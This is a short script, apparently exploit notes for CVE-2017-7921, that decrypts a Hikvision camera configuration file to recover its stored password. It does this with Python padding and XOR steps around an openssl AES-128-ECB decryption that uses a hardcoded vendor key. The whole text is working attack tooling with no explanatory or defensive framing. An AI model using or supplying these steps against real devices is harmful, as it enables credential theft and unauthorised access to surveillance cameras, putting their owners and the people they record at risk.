# hikvision_backdoor_password CVE-2017-7921
python3 - <<'PY'
from pathlib import Path

data = Path("configurationFile").read_bytes()
padding = (-len(data)) % 16

data += b'\x00' * padding

Path("configurationFile.padded").write_bytes(data)

print(f"Tamaño original: {len(data) - padding}")
print(f"Bytes añadidos: {padding}")
print(f"Tamaño preparado: {len(data)}")
PY

openssl enc -d -aes-128-ecb \
-in configurationFile.padded \
-out aes_decrypted.bin \
-K 279977f62f6cfd2d91cd75b889ce0c9a \
-nopad -nosalt

python3 - <<'PY'
from pathlib import Path

data = Path("aes_decrypted.bin").read_bytes().rstrip(b'\x00')
key = bytes.fromhex("738B5544")

result = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

Path("configuration_decrypted.bin").write_bytes(result)

print(f"Descifrado completado: {len(result)} bytes")
PY
